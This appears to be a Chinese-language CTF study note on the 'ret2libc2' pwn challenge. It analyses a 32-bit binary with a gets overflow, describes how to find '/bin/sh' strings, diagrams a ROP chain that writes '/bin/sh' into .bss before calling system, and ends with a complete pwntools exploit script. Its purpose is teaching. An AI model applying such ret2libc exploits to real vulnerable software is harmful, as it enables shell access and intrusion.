
- [[#这是一个新的议题，刚开始看到的时候也是感觉很难理解的，所幸现在终于完全弄明白了|这是一个新的议题，刚开始看到的时候也是感觉很难理解的，所幸现在终于完全弄明白了]]
- [[#这里提供几个用于查找特定字符串的方法：|这里提供几个用于查找特定字符串的方法：]]
	- [[#这里提供几个用于查找特定字符串的方法：#发现 程序 中 并没有 /bin/sh|发现 程序 中 并没有 /bin/sh]]
		- [[#发现 程序 中 并没有 /bin/sh#很巧妙的一个思路啊，被美到了|很巧妙的一个思路啊，被美到了]]
- [[#补充一下：没有/bin/sh 如果 $PATH 中有 sh /sh 也行|补充一下：没有/bin/sh 如果 $PATH 中有 sh /sh 也行]]
- [[#exp：|exp：]]



# 这是一个新的议题，刚开始看到的时候也是感觉很难理解的，所幸现在终于完全弄明白了

首先，我们先看一下IDA
![Pasted image 20260113183758.png](<../pictures/Pasted image 20260113183758.png>)

- 有 gets ， 那太棒了，因为可以栈溢出，然后checksec一下，只开了NX。

首先先确定栈溢出提权的关键要素是否就位。
1.  system函数
2. /bin/sh 字符串

用 `objdump -d ./ret2libc2 | grep system` 命令可以发现存在 system 函数

![Pasted image 20260113184016.png](<../pictures/Pasted image 20260113184016.png>)

# 这里提供几个用于查找特定字符串的方法：

**静态分析（有二进制文件）**：  
1. **IDA Pro**：Shift+F12 打开字符串窗口，直接查看地址。  
2. **objdump**：`objdump -s -j .rodata ./binary | grep "字符串"`  
3. **strings + radare2**：  
   - `strings -t x ./binary` 显示字符串及偏移  
   - 用 `rabin2 -s ./binary` 查看符号表字符串  

**动态调试（运行中）**：  
1. **GDB**：  
   - `info proc mappings` 找可读段（如 `.rodata`）  
   - `search "字符串"` 或 `find "字符串"`  
1. **pwntools**（Python）：  
   ```python
   from pwn import *
   elf = ELF('./binary')
   print(hex(elf.search(b'/bin/sh').__next__()))
   ```

**注意**：若字符串在栈/堆上，地址每次运行变化，需泄露或动态获取。


## 发现 程序 中 并没有 /bin/sh

- 这里考察了构造两个函数的ROP链
- 发现程序中是有 gets 函数的

> [!NOTION]
> 因为没有 `/bin/sh` ，所以需要 先通过gets函数 从交互那里获得/bin/sh 后，然后再调用 system 读取获得的数据 进行提权

### 很巧妙的一个思路啊，被美到了

先说一下原本的程序栈布局
（只针对x86程序，x64另有考虑）（每个线程只有一个栈（**这里目前只考虑单线程溢出**））



```
ebp                     ----- 低地址
...
...
c
b
a
main_next
main_ebp
func_space
...
func_space
esp                     ---- 高地址
```

- **这里需要注意一下：实际的栈布局是从高地址向下指向低地址的**



# 补充一下：没有/bin/sh 如果 $PATH 中有 sh /sh 也行

可以。  
`system("sh")` 通常能启动 shell（如果 `$PATH` 中有 `sh`，一般是软链接到 `bash` 或 `dash`）。  

**差异**：  
- `/bin/sh`：绝对路径，更可靠。  
- `sh`：依赖环境变量 `$PATH`，在受限环境（如某些 CTF 题）可能失败。  

**建议**：  
1. 优先用 `/bin/sh`  
2. 若无 `/bin/sh`，可尝试 `sh`  
3. 也可自行构造字符串 `"/bin/sh"` 到可写内存（如 `.bss` 段）


然后，就可以得到能提权的栈布局了！！！

```
ebp                     ----- 低地址
...
...
（c）bss_addr    ---- system的参数
（b）bss_addr    ---- gets函数的参数
（a）system_addr
（main_next）gets_addr
main_ebp
func_space
...
func_space
esp                     ---- 高地址
```


然后构建 payload 即可



# exp：

```python
from pwn import *

context(arch='i386', os='linux')

p = process('./ret2libc2')
# gdb.attach(p, "b *0x8048595")

payload = b'A' * 0x108 + p32(0)

payload += p32(0x80483b0)
payload += p32(0x80483d0)

bss = 0x804a02a

payload += p32(bss) 
payload += p32(bss)

p.sendlineafter(b"libc2", payload)

p.sendline(b"/bin/sh")

p.interactive()
```